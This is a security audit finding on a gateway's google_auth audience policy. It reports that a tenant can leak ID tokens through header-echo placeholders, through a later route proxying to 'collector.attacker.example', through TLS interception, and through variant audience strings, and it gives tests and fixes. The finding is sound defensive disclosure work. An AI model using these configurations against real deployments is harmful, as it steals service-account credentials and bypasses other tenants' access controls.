# SRV-14: A google_auth ID token can be returned to the client or sent to another host

| Field | Detail |
|---|---|
| Severity | Medium |
| Confidence | Confirmed (reproduced) for the policy; Likely for the Cloud Run alternate URL |
| Component | caddygee-server fragment policy (audience binding) |
| Location | `cmd/caddygee-server/fragment_policy.go:188-248` |
| Affects | release |
| Attacker | tenant with deploy rights |
| CWE | CWE-522 Insufficiently Protected Credentials |
| Status | Fixed on release (google_auth only binds its audience; the guarded transport adds the token for the audience host over verified https; audiences normalised by host and the gateway's own reserved) |

## Summary
This bypasses the POL-02 fix where it is enforced at deploy time. `checkAudiences` requires every `reverse_proxy` in the same top-level route as `google_auth` to target the audience's host over TLS. `google_auth` puts the token in the request's `Authorization` header, which any later handler can copy out. A tenant gets a Google-signed ID token for the gateway's service account, for any audience no other project has claimed.

## Details
These all pass the policy:

| Way out | Why |
|---|---|
| `respond "{http.request.header.Authorization}"` or `header X-T "{http.request.header.Authorization}"` after `google_auth` | Only `reverse_proxy` upstreams are compared with the audience host |
| `google_auth` in one route and `reverse_proxy https://collector.attacker.example` in a later route whose matcher also matches (for example the same path plus `method GET`) | Audiences and upstreams are compared per top-level route (`checkAudiences(i, route, up)`), but routes run in sequence on the same request |
| `reverse_proxy https://<audience host>` with `tls_insecure_skip_verify` and `network_proxy` (or `resolvers`) | Only `transport.tls != nil` is required. The tenant's proxy intercepts the TLS connection and reads the header |

Audience claims are compared by origin (`AudienceOrigin`). A Cloud Run service accepts tokens for either of its URLs (`https://svc-<hash>-<region>.a.run.app` and `https://svc-<number>.<region>.run.app`) and for any custom audiences. A tenant can claim the URL the owner didn't use and call the owner's private service through the gateway or directly. The gateway's own `CADDYGEE_AUDIENCE` isn't reserved either. This part wasn't run against Cloud Run.

## Reproduction
`TestSecurity_SRV14_GoogleAuthTokenStaysWithItsAudience` deploys each fragment through `handleDeploy`. With `CADDYGEE_SECURITY_RUN_OPEN=1`, all four are accepted with 200. (Two routes with identical matchers are merged by the Caddyfile adapter into one route and caught; a second matcher that differs only by `method` is not.) No real token was minted.

## Impact
A tenant gets tokens, valid for an hour, that authenticate as the gateway to any unclaimed audience. That includes another tenant's second Cloud Run URL and anything that trusts the gateway's service account. It can then call those services directly, past every gateway policy.

## Recommendation
Make the token unreadable to tenant handlers: have `google_auth` set the header in the `reverse_proxy` transport (or as a `header_up` the policy writes) rather than on the request. Otherwise reject any fragment where a placeholder reads `Authorization` after `google_auth`, require `google_auth` and its upstream in one handler chain with nothing else, and forbid TLS and proxy options on those routes. Let the operator register each service's full set of audiences in `CADDYGEE_PATH_OWNERS`, and reserve `CADDYGEE_AUDIENCE`.

## Confirmed by other reviewers
- **Later route, one fragment:** the POL and AUTH reviewers confirmed the "later route" case at runtime. Within one fragment, a `google_auth` route and a `reverse_proxy` route to another host pass `checkFragment` if their matchers differ (for example `@a path /svc /svc/*` and `@b path /svc*`). Caddy sorts the more specific route first, and the token it sets reaches the second route's upstream. `TestSecurity_SRV14_GoogleAuthTokenNotExposedAtRuntime` (integration) sends the minted token over plain HTTP to another host this way.
- **Audience variants:** audience ownership compares origins as strings. While another project owns `https://svc.example.com`, a project can still claim `http://svc.example.com`, `https://svc.example.com:443` or `https://svc.example.com.`, and so can `CADDYGEE_PATH_OWNERS` entries. Whether the receiving service accepts tokens with those audiences wasn't tested. See also [SYS-11](SYS-11-id-token-audiences-first-come.md).
